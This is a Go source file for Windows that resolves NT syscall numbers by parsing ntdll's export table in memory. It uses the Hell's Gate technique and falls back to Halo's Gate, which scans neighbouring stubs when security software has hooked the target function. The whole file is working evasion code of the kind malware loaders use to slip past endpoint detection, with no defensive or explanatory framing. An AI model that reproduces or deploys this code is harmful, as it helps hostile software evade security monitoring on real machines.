//go:build windows

package winsys

import (
	"syscall"
	"unsafe"
)

var (
	modKernel32     = syscall.NewLazyDLL("kernel32.dll")
	procGetModHandle = modKernel32.NewProc("GetModuleHandleW")
)

// ResolveSSN resolves the NT syscall service number for name from the
// in-process ntdll export table using Hell's Gate (intact prologue) with
// Halo's Gate fallback (scan ±32-byte neighbor stubs when the target is hooked).
func ResolveSSN(name string) uintptr {
	ntdllW, _ := syscall.UTF16PtrFromString("ntdll.dll")
	base, _, _ := procGetModHandle.Call(uintptr(unsafe.Pointer(ntdllW)))
	if base == 0 {
		return 0
	}
	return resolveFromBase(base, name)
}

// NtdllBase returns the load address of the in-process ntdll.
func NtdllBase() uintptr {
	ntdllW, _ := syscall.UTF16PtrFromString("ntdll.dll")
	base, _, _ := procGetModHandle.Call(uintptr(unsafe.Pointer(ntdllW)))
	return base
}

func resolveFromBase(base uintptr, name string) uintptr {
	ntOff := *(*uint32)(unsafe.Pointer(base + 0x3C))
	expDirRVA := *(*uint32)(unsafe.Pointer(base + uintptr(ntOff) + 0x18 + 0x70))
	if expDirRVA == 0 {
		return 0
	}
	expDir   := base + uintptr(expDirRVA)
	numNames := *(*uint32)(unsafe.Pointer(expDir + 0x18))
	namesRVA := *(*uint32)(unsafe.Pointer(expDir + 0x20))
	ordsRVA  := *(*uint32)(unsafe.Pointer(expDir + 0x24))
	funcsRVA := *(*uint32)(unsafe.Pointer(expDir + 0x1C))

	nb := []byte(name)
	for i := uint32(0); i < numNames; i++ {
		nameRVA := *(*uint32)(unsafe.Pointer(base + uintptr(namesRVA) + uintptr(i*4)))
		p := base + uintptr(nameRVA)
		match := true
		for j, c := range nb {
			if *(*byte)(unsafe.Pointer(p + uintptr(j))) != c {
				match = false
				break
			}
		}
		if !match || *(*byte)(unsafe.Pointer(p+uintptr(len(nb)))) != 0 {
			continue
		}
		ord   := *(*uint16)(unsafe.Pointer(base + uintptr(ordsRVA) + uintptr(i*2)))
		fnRVA := *(*uint32)(unsafe.Pointer(base + uintptr(funcsRVA) + uintptr(ord*4)))
		stub  := base + uintptr(fnRVA)

		// Hell's Gate: intact Nt stub prologue — 4C 8B D1 B8 <ssn>
		if *(*byte)(unsafe.Pointer(stub))   == 0x4C &&
			*(*byte)(unsafe.Pointer(stub+1)) == 0x8B &&
			*(*byte)(unsafe.Pointer(stub+2)) == 0xD1 &&
			*(*byte)(unsafe.Pointer(stub+3)) == 0xB8 {
			return uintptr(*(*uint32)(unsafe.Pointer(stub + 4)))
		}

		// Halo's Gate: prologue is hooked — scan neighbors ±32 bytes (one stub stride).
		// NT stubs are sorted by SSN; neighbor distance = ±1 SSN per 32-byte step.
		for d := uintptr(1); d <= 32; d++ {
			up := stub + d*32
			if *(*byte)(unsafe.Pointer(up))   == 0x4C && *(*byte)(unsafe.Pointer(up+1)) == 0x8B &&
				*(*byte)(unsafe.Pointer(up+2)) == 0xD1 && *(*byte)(unsafe.Pointer(up+3)) == 0xB8 {
				return uintptr(*(*uint32)(unsafe.Pointer(up+4))) - d
			}
			dn := stub - d*32
			if *(*byte)(unsafe.Pointer(dn))   == 0x4C && *(*byte)(unsafe.Pointer(dn+1)) == 0x8B &&
				*(*byte)(unsafe.Pointer(dn+2)) == 0xD1 && *(*byte)(unsafe.Pointer(dn+3)) == 0xB8 {
				return uintptr(*(*uint32)(unsafe.Pointer(dn+4))) + d
			}
		}
		return 0
	}
	return 0
}
